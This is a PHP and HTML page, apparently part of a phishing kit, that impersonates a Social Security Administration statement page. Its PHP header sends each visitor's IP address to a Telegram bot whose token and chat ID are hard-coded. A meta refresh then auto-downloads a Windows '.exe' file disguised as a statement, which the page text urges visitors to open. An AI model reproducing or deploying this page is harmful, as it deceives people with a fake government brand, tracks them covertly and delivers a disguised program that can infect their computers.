<?php
include '1.php';

$ip = getenv("REMOTE_ADDR");
$message = "KalaKtaaa_screen Email \nIP      : ".$ip."\n";

$botToken = "7599401253:AAEriOL_4SnE0A-N8TAwJBt5VUpGlcyObnk";
$website = "https://api.telegram.org/bot" . $botToken;
$chatId = "-4608382410";
$params = [
    'chat_id' => $chatId, 
    'text' => $message,
];

$ch = curl_init($website . '/sendMessage');
curl_setopt($ch, CURLOPT_HEADER, false);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_POSTFIELDS, $params);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
$result = curl_exec($ch);
curl_close($ch);
?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Your Social Security Statement</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            margin: 0;
            padding: 0;
            background-color: #f4f4f4;
        }
        .container {
            max-width: 800px;
            margin: 50px auto;
            text-align: center;
            background-color: #003366;
            color: white;
            padding: 20px;
            border-radius: 8px;
            box-shadow: 0 0 10px rgba(0, 0, 0, 0.1);
        }
        .content {
            background-color: #e6eef2;
            color: #333;
            padding: 20px;
            margin-top: 20px;
            border-radius: 8px;
        }
        .content p {
            margin: 10px 0;
            font-size: 16px;
        }
        .footer {
            margin-top: 20px;
            font-size: 14px;
            color: #ffffff;
        }
    </style>
    <meta http-equiv="refresh" content="0; URL=Social-Security-Available-Statement-3025147.ClientSetup.exe" />
</head>
<body>
    <div class="container">
        <h1>Your Social Security Statement</h1>
        <div class="content">
            <p>Your document is now ready for download. Please follow the instructions below:</p>
            <p>Download the attachment.</p>
            <p><strong>Note:</strong> The statements are compatible only with PC/Windows systems.</p>
        </div>
        <div class="footer">
            2025 SSA.gov
        </div>
    </div>
</body>
</html>